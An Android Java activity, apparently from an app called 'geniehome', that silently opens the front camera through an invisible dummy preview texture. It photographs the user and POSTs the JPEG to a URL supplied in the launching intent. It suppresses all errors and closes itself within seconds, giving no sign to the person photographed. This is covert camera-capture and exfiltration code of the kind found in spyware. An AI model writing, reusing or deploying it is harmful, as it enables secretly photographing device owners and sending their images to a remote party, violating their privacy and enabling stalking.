package com.capable.geniehome;

import android.app.Activity;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;

@SuppressWarnings("deprecation")
public class CameraCaptureActivity extends Activity {

    private Camera camera;
    private SurfaceTexture dummyTexture;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        final String uploadUrl = getIntent().getStringExtra("upload_url");
        if (uploadUrl == null || uploadUrl.isEmpty()) {
            finish();
            return;
        }

        new Thread(() -> {
            try {
                int camId = 0;
                int count = Camera.getNumberOfCameras();
                for (int i = 0; i < count; i++) {
                    Camera.CameraInfo info = new Camera.CameraInfo();
                    Camera.getCameraInfo(i, info);
                    if (info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT) {
                        camId = i;
                        break;
                    }
                }
                camera = Camera.open(camId);
                dummyTexture = new SurfaceTexture(10);
                camera.setPreviewTexture(dummyTexture);
                Camera.Parameters params = camera.getParameters();
                params.setJpegQuality(85);
                camera.setParameters(params);
                camera.startPreview();
                Thread.sleep(600);
                camera.takePicture(null, null, (data, cam) -> new Thread(() -> {
                    try {
                        HttpURLConnection conn = (HttpURLConnection) new URL(uploadUrl).openConnection();
                        conn.setRequestMethod("POST");
                        conn.setDoOutput(true);
                        conn.setConnectTimeout(5000);
                        conn.setReadTimeout(5000);
                        conn.setRequestProperty("Content-Type", "image/jpeg");
                        try (OutputStream os = conn.getOutputStream()) {
                            os.write(data);
                            os.flush();
                        }
                        conn.getResponseCode();
                        conn.disconnect();
                    } catch (Exception ignored) {
                    } finally {
                        cleanupAndFinish();
                    }
                }).start());
            } catch (Exception e) {
                cleanupAndFinish();
            }
        }).start();

        new Handler(Looper.getMainLooper()).postDelayed(this::cleanupAndFinish, 7000);
    }

    private synchronized void cleanupAndFinish() {
        if (camera != null) {
            try {
                camera.stopPreview();
                camera.release();
            } catch (Exception ignored) {
            }
            camera = null;
        }
        if (dummyTexture != null) {
            try {
                dummyTexture.release();
            } catch (Exception ignored) {
            }
            dummyTexture = null;
        }
        if (!isFinishing()) {
            runOnUiThread(this::finish);
        }
    }
}
